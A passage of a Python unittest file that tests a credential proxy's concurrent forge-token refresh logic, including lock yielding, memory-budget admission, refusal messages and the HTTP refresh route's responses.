        self.assertFalse(verb.is_alive())
        self.assertEqual(["ok"], results)
        self.assertEqual(0, executor._covered_refresh_waiters)

    def _convoy(self, outcome=None):
        """A route refresher parked in its budget wait with the lock held,
        then a vcs verb holding the only admission calls the refresh. Returns
        (verb results, route results, helper calls) once both have finished;
        the helper's outcome is `outcome`, returned or raised."""
        executor = self._budgeted_executor(admits=1)
        entered = threading.Event()
        finish = threading.Event()
        self.addCleanup(finish.set)
        calls = []

        def blocking_helper(*args, **kwargs):
            calls.append(threading.current_thread().name)
            entered.set()
            finish.wait(5)
            if isinstance(outcome, Exception):
                raise outcome
            return subprocess.CompletedProcess([], 0, "", "")

        held = threading.Event()
        go = threading.Event()
        self.addCleanup(go.set)
        verb_results = []

        def vcs_verb():
            try:
                with executor.request_slot():
                    held.set()
                    go.wait(5)
                    executor.refresh_forge_credential("github", "gke-agentic/infra")
                verb_results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                verb_results.append(exc)

        # Long, so the route caller cannot get out of the knot by timing out.
        with mock.patch.object(executor, "_run_forge_helper", blocking_helper), \
             mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 120):
            verb = threading.Thread(target=vcs_verb, name="verb", daemon=True)
            verb.start()
            self.assertTrue(held.wait(5))
            one_reservation = executor.reserved_bytes
            route_results = []
            route = self._refresh_in_thread(executor, route_results)
            # The route caller holds the lock and waits for the budget.
            self._wait_until(lambda: executor.queued_requests > 0)
            self.assertTrue(executor._refresh_lock.locked())
            go.set()
            # The verb runs the helper under its own reservation while the
            # route caller, out of the admission queue, waits behind it.
            self.assertTrue(entered.wait(5))
            self.assertEqual(["verb"], calls)
            self.assertTrue(route.is_alive())
            self.assertEqual(0, executor.queued_requests)
            self.assertEqual(one_reservation, executor.reserved_bytes)
            self.assertEqual(0, executor._covered_refresh_waiters)
            finish.set()
            verb.join(5)
            route.join(5)
            self.assertFalse(verb.is_alive() or route.is_alive())
        self.assertEqual(1, len(calls))
        self.assertEqual(0, executor._covered_refresh_waiters)
        self.assertFalse(executor._refresh_lock.locked())
        self.assertEqual(0, executor.reserved_bytes)
        return verb_results, route_results

    def test_a_route_holder_waiting_for_the_budget_yields_the_lock_to_a_vcs_verb_and_coalesces(self):
        verb_results, route_results = self._convoy()
        self.assertEqual(["ok"], verb_results)
        self.assertEqual(["ok"], route_results)

    def test_a_route_caller_that_yields_after_its_arrival_bound_still_coalesces(self):
        # The route caller spends most of its arrival bound waiting for the
        # lock, then parks in the budget wait on that wait's own clock, and
        # yields to the vcs verb only after the arrival bound has passed. Its
        # wait for the verb is bounded from the yield, so it coalesces.
        bound = 2.0
        executor = self._budgeted_executor(admits=1)
        entered = threading.Event()
        finish = threading.Event()
        self.addCleanup(finish.set)
        calls = []

        def blocking_helper(*args, **kwargs):
            calls.append(threading.current_thread().name)
            entered.set()
            finish.wait(5)
            return subprocess.CompletedProcess([], 0, "", "")

        held = threading.Event()
        go = threading.Event()
        self.addCleanup(go.set)
        verb_results = []

        def vcs_verb():
            try:
                with executor.request_slot():
                    held.set()
                    go.wait(10)
                    executor.refresh_forge_credential("github", "gke-agentic/infra")
                verb_results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                verb_results.append(exc)

        with mock.patch.object(executor, "_run_forge_helper", blocking_helper), \
             mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", bound):
            verb = threading.Thread(target=vcs_verb, name="verb", daemon=True)
            verb.start()
            self.assertTrue(held.wait(5))
            executor._refresh_lock.acquire()
            started = time.monotonic()
            route_results = []
            route = self._refresh_in_thread(executor, route_results)
            # Margins, one-directional: the lock is released inside the
            # route caller's arrival bound, and the verb arrives after it.
            time.sleep(0.75 * bound)
            executor._refresh_lock.release()
            self._wait_until(lambda: executor.queued_requests > 0)
            time.sleep(max(0.0, started + 1.25 * bound - time.monotonic()))
            self.assertTrue(route.is_alive())
            go.set()
            self.assertTrue(entered.wait(5))
            finish.set()
            verb.join(5)
            route.join(5)
            self.assertFalse(verb.is_alive() or route.is_alive())
        self.assertEqual(["ok"], verb_results)
        self.assertEqual(["ok"], route_results)
        self.assertEqual(["verb"], calls)
        self.assertEqual(0, executor.reserved_bytes)

    def _refused_waiting_for_covered_refreshers(self, yielded):
        executor = self._budgeted_executor(admits=1)
        with executor._slot_condition:
            executor._covered_refresh_waiters = 1
        queued_at = time.monotonic() - credential_proxy.COMMAND_SLOT_WAIT_SECONDS - 1
        with self.assertRaises(credential_proxy.CommandSlotUnavailable) as refused:
            executor._await_covered_refreshers(
                "github",
                queued_at + credential_proxy.COMMAND_SLOT_WAIT_SECONDS,
                None,
                yielded_since=queued_at if yielded else None,
            )
        return str(refused.exception)

    def test_a_route_caller_refused_after_yielding_says_so_with_the_time_it_spent(self):
        text = self._refused_waiting_for_covered_refreshers(yielded=True)
        self.assertIn("stepped aside", text)
        self.assertNotIn("for another refresh to finish", text)
        seconds = int(re.search(r"waited (\d+)s", text).group(1))
        self.assertGreaterEqual(seconds, 60)

    def test_a_route_caller_refused_before_yielding_keeps_the_lock_wait_text(self):
        text = self._refused_waiting_for_covered_refreshers(yielded=False)
        self.assertEqual(
            "a github credential refresh waited 60s for another refresh to finish; retry shortly",
            text,
        )

    def test_a_route_holder_that_yielded_raises_the_vcs_verbs_recorded_failure(self):
        verb_results, route_results = self._convoy(outcome=RuntimeError("Minty unavailable"))
        self.assertIsInstance(verb_results[0], RuntimeError)
        self.assertIs(verb_results[0], route_results[0])

    def test_a_slot_less_reserver_asked_to_yield_leaves_no_ticket_and_no_reservation(self):
        executor = self._budgeted_executor(admits=1)
        self._hold_the_budget(executor)
        held = executor.reserved_bytes
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 120):
            with self.assertRaises(credential_proxy.AdmissionYielded):
                with executor._admit(takes_slot=False, caller=None, yield_when=lambda: True):
                    self.fail("admitted")
        self.assertEqual(0, executor.queued_requests)
        self.assertEqual(held, executor.reserved_bytes)

    def test_an_admission_given_a_deadline_is_refused_at_it_not_at_the_wait_bound(self):
        executor = self._budgeted_executor(admits=1)
        self._hold_the_budget(executor)
        held = executor.reserved_bytes
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 120):
            started = time.monotonic()
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as refused:
                with executor._admit(takes_slot=False, caller=None, deadline=started + 0.3):
                    self.fail("admitted")
            self.assertLess(time.monotonic() - started, 5)
        self.assertIn("without fitting", str(refused.exception))
        self.assertEqual(0, executor.queued_requests)
        self.assertEqual(held, executor.reserved_bytes)

    def _yield_to_a_verb_of_another_org(self, executor, calls):
        """Start a vcs verb holding the only admission and a route caller
        parked in its budget wait with the lock held; the verb then refreshes
        another org's repository, so the route caller yields to it and its
        re-check stays stale. The helper stub answers the scoped set as the
        repository it was given. Returns (route thread, route results, verb
        results, leave event); the verb holds its admission until `leave`."""
        verb_started = threading.Event()

        def helper(provider, helper_path, arguments, action, log_success=False):
            name = threading.current_thread().name
            calls.append(name)
            if name == "verb":
                verb_started.set()
            return subprocess.CompletedProcess([], 0, arguments[0] + "\n", "")

        patch = mock.patch.object(executor, "_run_forge_helper", helper)
        patch.start()
        self.addCleanup(patch.stop)
        held = threading.Event()
        go = threading.Event()
        leave = threading.Event()
        threads = []
        # Joined after the events below are set, so cleanup does not wait out
        # the verb's own timeout.
        self.addCleanup(lambda: [thread.join(10) for thread in threads])
        self.addCleanup(go.set)
        self.addCleanup(leave.set)
        verb_results = []

        def vcs_verb():
            try:
                with executor.request_slot():
                    held.set()
                    go.wait(10)
                    executor.refresh_forge_credential("github", "other-org/infra")
                    verb_results.append("ok")
                    leave.wait(10)
            except Exception as exc:  # surfaced by the assertions
                verb_results.append(exc)

        route_results = []

        def route_caller():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
                route_results.append("ok")
            except Exception as exc:  # surfaced by the assertions
                route_results.append(exc)

        verb = threading.Thread(target=vcs_verb, name="verb", daemon=True)
        threads.append(verb)
        verb.start()
        self.assertTrue(held.wait(5))
        route = threading.Thread(target=route_caller, name="route", daemon=True)
        threads.append(route)
        route.start()
        self._wait_until(lambda: executor.queued_requests > 0)
        self.assertTrue(executor._refresh_lock.locked())
        go.set()
        self.assertTrue(verb_started.wait(5))
        return route, route_results, verb_results, leave

    def test_a_route_caller_still_stale_after_its_yield_gives_the_lock_up_to_a_verb_that_holds_the_budget(self):
        _without_interactive_headroom(self)
        # After its one yield the route caller re-takes the lock and waits for
        # the budget again. A second vcs verb, admitted meanwhile and so
        # holding the budget it waits for, needs that lock: the route caller
        # gives it up at once, told it stepped aside, rather than holding it
        # to the yield bound against the verb.
        executor = self._budgeted_executor(admits=2)
        calls = []
        helper_gate = threading.Event()
        verb_started = threading.Event()

        def helper(provider, helper_path, arguments, action, log_success=False):
            name = threading.current_thread().name
            calls.append(name)
            if name == "verb":
                verb_started.set()
                helper_gate.wait(10)
            return subprocess.CompletedProcess([], 0, arguments[0] + "\n", "")

        patch = mock.patch.object(executor, "_run_forge_helper", helper)
        patch.start()
        self.addCleanup(patch.stop)
        events = {name: threading.Event() for name in (
            "exec_held", "exec_leave", "verb_held", "verb_go", "verb_leave",
            "second_held", "second_go", "second_leave",
        )}
        threads = []
        self.addCleanup(lambda: [thread.join(10) for thread in threads])
        for name in ("exec_leave", "verb_go", "verb_leave", "second_go", "second_leave"):
            self.addCleanup(events[name].set)
        self.addCleanup(helper_gate.set)
        results = {"verb": [], "route": [], "second": []}

        def exec_holder():
            with executor.request_slot():
                events["exec_held"].set()
                events["exec_leave"].wait(10)

        def vcs_verb(name, repository, go, leave):
            def run():
                try:
                    with executor.request_slot():
                        events[name + "_held"].set()
                        go.wait(10)
                        executor.refresh_forge_credential("github", repository)
                        results[name].append("ok")
                        leave.wait(10)
                except Exception as exc:  # surfaced by the assertions
                    results[name].append(exc)
            return run

        def route_caller():
            try:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
                results["route"].append("ok")
            except Exception as exc:  # surfaced by the assertions
                results["route"].append(exc)

        def start(name, target):
            thread = threading.Thread(target=target, name=name, daemon=True)
            threads.append(thread)
            thread.start()
            return thread

        # Long, so nobody gets out by timing out.
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 120):
            start("exec", exec_holder)
            self.assertTrue(events["exec_held"].wait(5))
            start("verb", vcs_verb("verb", "other-org/infra", events["verb_go"], events["verb_leave"]))
            self.assertTrue(events["verb_held"].wait(5))
            # Both admissions held: the route caller takes the free lock and
            # parks in its budget wait.
            route = start("route", route_caller)
            self._wait_until(lambda: executor.queued_requests > 0)
            self.assertTrue(executor._refresh_lock.locked())
            # The first verb needs a refresh: the route caller yields, the
            # verb's helper starts and is held open.
            events["verb_go"].set()
            self.assertTrue(verb_started.wait(5))
            # While the route caller is out of the admission queue (waiting
            # to re-take the lock), the exec leaves and a second verb takes
            # its admission: the budget is full again, held by the two verbs.
            second = start("second", vcs_verb("second", "third-org/infra", events["second_go"], events["second_leave"]))
            events["exec_leave"].set()
            self.assertTrue(events["second_held"].wait(5))
            # The first verb's helper finishes (another org's token), and the
            # route caller, the only waiter, re-takes the lock and reserves
            # again: still stale, budget full, so it parks with the lock held.
            helper_gate.set()
            self._wait_until(lambda: results["verb"] == ["ok"])
            self._wait_until(lambda: executor.queued_requests > 0 and executor._refresh_lock.locked())
            self.assertEqual(["verb"], calls)
            # The second verb now needs a refresh and counts itself: the route
            # caller steps aside for good and the verb runs its helper under
            # the budget it already holds, well inside the route caller's
            # yield bound.
            events["second_go"].set()
            self._wait_until(lambda: results["second"] == ["ok"])
            route.join(5)
            self.assertFalse(route.is_alive())
            events["verb_leave"].set()
            events["second_leave"].set()
        self.assertEqual(["verb", "second"], calls)
        self.assertEqual(1, len(results["route"]))
        refusal = results["route"][0]
        self.assertIsInstance(refusal, credential_proxy.CommandSlotUnavailable)
        self.assertIn("stepped aside", str(refusal))
        self.assertIn("child memory budget", str(refusal))
        self.assertNotIn("without fitting", str(refusal))
        self.assertEqual(0, executor._covered_refresh_waiters)
        self.assertFalse(executor._refresh_lock.locked())

    def test_a_route_caller_still_stale_after_its_yield_reserves_on_the_yield_bound_without_yielding(self):
        # Structural, not timed: the reservation after the yield is handed the
        # deadline the wait for the verb and the re-take ran on, and still
        # watches the covered count (a verb counting itself ends the attempt,
        # the test above); the budget stays held, so that wait is refused.
        executor = self._budgeted_executor(admits=1)
        calls = []
        reservations = []
        real_reserve = executor.reserve_child_memory

        def spy_reserve(caller=None, yield_when=None, deadline=None, queued_at=None):
            reservations.append({"yield_when": yield_when, "deadline": deadline, "queued_at": queued_at})
            return real_reserve(
                caller=caller, yield_when=yield_when, deadline=deadline, queued_at=queued_at
            )

        yield_deadlines = []
        real_await = executor._await_covered_refreshers

        def spy_await(provider, deadline, caller, **kwargs):
            yield_deadlines.append(deadline)
            return real_await(provider, deadline, caller, **kwargs)

        with mock.patch.object(executor, "reserve_child_memory", spy_reserve), \
             mock.patch.object(executor, "_await_covered_refreshers", spy_await), \
             mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 2.0):
            route, route_results, _, _ = self._yield_to_a_verb_of_another_org(executor, calls)
            route.join(10)
            self.assertFalse(route.is_alive())
        self.assertEqual(2, len(reservations))
        self.assertIsNone(reservations[0]["deadline"])
        self.assertIsNotNone(reservations[0]["yield_when"])
        self.assertEqual(1, len(yield_deadlines))
        self.assertEqual(yield_deadlines[0], reservations[1]["deadline"])
        self.assertIsNotNone(reservations[1]["yield_when"])
        # The second leg is handed the first's arrival, so the one admission
        # is observed from it; the first measures its own.
        self.assertIsNone(reservations[0]["queued_at"])
        self.assertIsNotNone(reservations[1]["queued_at"])
        self.assertLessEqual(reservations[1]["queued_at"], reservations[1]["deadline"])
        self.assertIsInstance(route_results[0], credential_proxy.CommandSlotUnavailable)
        # Reworded for the leg it ran on: stepped aside, with the budget's
        # figures, never `_admit`'s text naming the full wait bound.
        refusal = str(route_results[0])
        self.assertIn("stepped aside for; the child memory budget is ", refusal)
        self.assertRegex(refusal, r"\d+ MiB in use of \d+ MiB: \d+ MiB reserved for children")
        self.assertNotIn("without fitting", refusal)
        self.assertNotIn("waited 2.0s", refusal)
        self.assertNotIn("waited 60s", refusal)
        self.assertEqual(["verb"], calls)

    def test_a_route_refresher_gives_up_on_a_held_refresh_lock_at_the_bound(self):
        # Whoever holds the lock -- here, another provider's helper -- the
        # route's wait for it is bounded like admission.
        executor = self._budgeted_executor(admits=2)
        executor._refresh_lock.acquire()
        self.addCleanup(executor._refresh_lock.release)
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.3):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as refused:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
        self.assertIn("for another refresh to finish", str(refused.exception))
        self.assertEqual(0, executor.reserved_bytes)

    def test_with_the_budget_off_a_route_refresher_behind_a_running_helper_is_refused_at_the_bound(self):
        executor = self._budgeted_executor(admits=2)
        executor.children_budget_bytes = None
        results = []
        first, finish, calls = self._start_blocking_refresh(executor, results)
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.3):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as refused:
                executor.refresh_forge_credential("github", "gke-agentic/infra")
        self.assertEqual(
            "a github credential refresh waited 0.3s for another refresh to finish; retry shortly",
            str(refused.exception),
        )
        finish.set()
        first.join(5)
        self.assertEqual(["ok"], results)
        self.assertEqual(1, len(calls))

    def test_a_refresher_that_hangs_up_waiting_for_the_lock_raises_and_reserves_nothing(self):
        executor = self._budgeted_executor(admits=2)
        results = []
        first, finish, calls = self._start_blocking_refresh(executor, results)
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        second_results = []
        second = self._refresh_in_thread(executor, second_results, caller=ours)
        time.sleep(2 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
        theirs.close()
        second.join(5)
        self.assertFalse(second.is_alive())
        self.assertIsInstance(second_results[0], credential_proxy.CallerHungUp)
        self.assertEqual(
            "the caller disconnected while waiting for the refresh lock",
            str(second_results[0]),
        )
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        finish.set()
        first.join(5)
        self.assertEqual(["ok"], results)
        self.assertEqual(1, len(calls))
        self.assertEqual(0, executor.reserved_bytes)


class ForgeRefreshRouteTest(unittest.TestCase):
    """What `POST /v1/forge/refresh` answers, and what it declines to say."""

    def _post(self, body, connection=None, **executor):
        handler = CredentialProxyHandler.__new__(CredentialProxyHandler)
        if connection is not None:
            handler.connection = connection
        handler.max_request_bytes = 10 * 1024 * 1024
        encoded = json.dumps(body).encode()
        handler.headers = {"Content-Length": str(len(encoded))}
        handler.rfile = io.BytesIO(encoded)
        handler.executor = types.SimpleNamespace(**executor)
        replies = []
        handler._json = lambda status, payload: replies.append((status, payload))
        handler.log_message = lambda *args: None
        with mock.patch.object(credential_proxy, "repository_is_managed", return_value=True):
            handler._handle_forge_refresh()
        return replies

    def test_a_refreshed_credential_names_the_forge_that_holds_it(self):
        calls = []
        replies = self._post(
            {"repository": "gke-agentic/infra"},
            refresh_forge_credential=lambda provider, repository, caller=None: calls.append(
                (provider, repository)
            ),
        )

        self.assertEqual(calls, [("github", "gke-agentic/infra")])
        self.assertEqual(
            replies, [(HTTPStatus.OK, {"status": "refreshed", "forge": "github"})]
        )

    def test_a_failure_answers_a_reason_code_and_no_detail(self):
        refusal = "Minty returned error (HTTP 403): installation not found"

        def fail(provider, repository, caller=None):
            raise RuntimeError(refusal)

        with self.assertLogs(credential_proxy.LOGGER, level="WARNING"):
            replies = self._post(
                {"repository": "gke-agentic/infra"}, refresh_forge_credential=fail
            )

        status, payload = replies[0]
        self.assertEqual(status, HTTPStatus.BAD_GATEWAY)
        self.assertEqual(payload["code"], "FORGE_TOKEN_REFRESH_FAILED")
        self.assertNotIn(refusal, json.dumps(payload))

    def test_a_host_this_install_serves_no_credential_for_is_refused(self):
        replies = self._post(
            {"repository": "https://git.example.invalid/acme/infra"},
            refresh_forge_credential=lambda provider, repository, caller=None: self.fail(
                "refreshed a credential for an unknown host"
            ),
        )

        self.assertNotEqual(replies[0][0], HTTPStatus.OK)

    def test_the_route_hands_its_connection_to_the_refresh(self):
        # Review focus 5: the caller is passed so a hang-up while queued for
        # the budget is noticed; a stub without the keyword would be a
        # TypeError the generic branch reads as a 502.
        seen = {}

        def record(provider, repository, caller=None):
            seen["caller"] = caller

        handler_connection = object()
        replies = self._post(
            {"repository": "gke-agentic/infra"}, refresh_forge_credential=record,
            connection=handler_connection,
        )
        self.assertIs(handler_connection, seen["caller"])
        self.assertEqual(HTTPStatus.OK, replies[0][0])

    def test_a_refresh_refused_by_the_budget_answers_the_busy_503(self):
        def busy(provider, repository, caller=None):
            raise credential_proxy.CommandSlotUnavailable(
                "the credential proxy is at its child memory budget (128 MiB in use of 832 MiB: "
                "128 MiB reserved for children, 0 MiB of output allowance for 0 requests)"
            )

        with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
            replies = self._post({"repository": "gke-agentic/infra"}, refresh_forge_credential=busy)
        status, payload = replies[0]
        self.assertEqual(HTTPStatus.SERVICE_UNAVAILABLE, status)
        self.assertEqual("CREDENTIAL_PROXY_BUSY", payload["code"])
        self.assertIn("child memory budget", payload["error"])
        # The log line carries the refusal, so it says what held the refresh.
        self.assertTrue(
            any(
                "credential refresh queued too long: the credential proxy is at its child memory budget"
                in line
                for line in logs.output
            ),
            logs.output,
        )

    def test_a_caller_that_hangs_up_while_queued_gets_no_response(self):
        why = "the caller disconnected while waiting for the refresh lock"

        def gone(provider, repository, caller=None):
            raise credential_proxy.CallerHungUp(why)

        with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
            replies = self._post({"repository": "gke-agentic/infra"}, refresh_forge_credential=gone)
        self.assertEqual([], replies)
        self.assertTrue(any("abandoned: " + why in line for line in logs.output), logs.output)


if __name__ == "__main__":
    unittest.main()
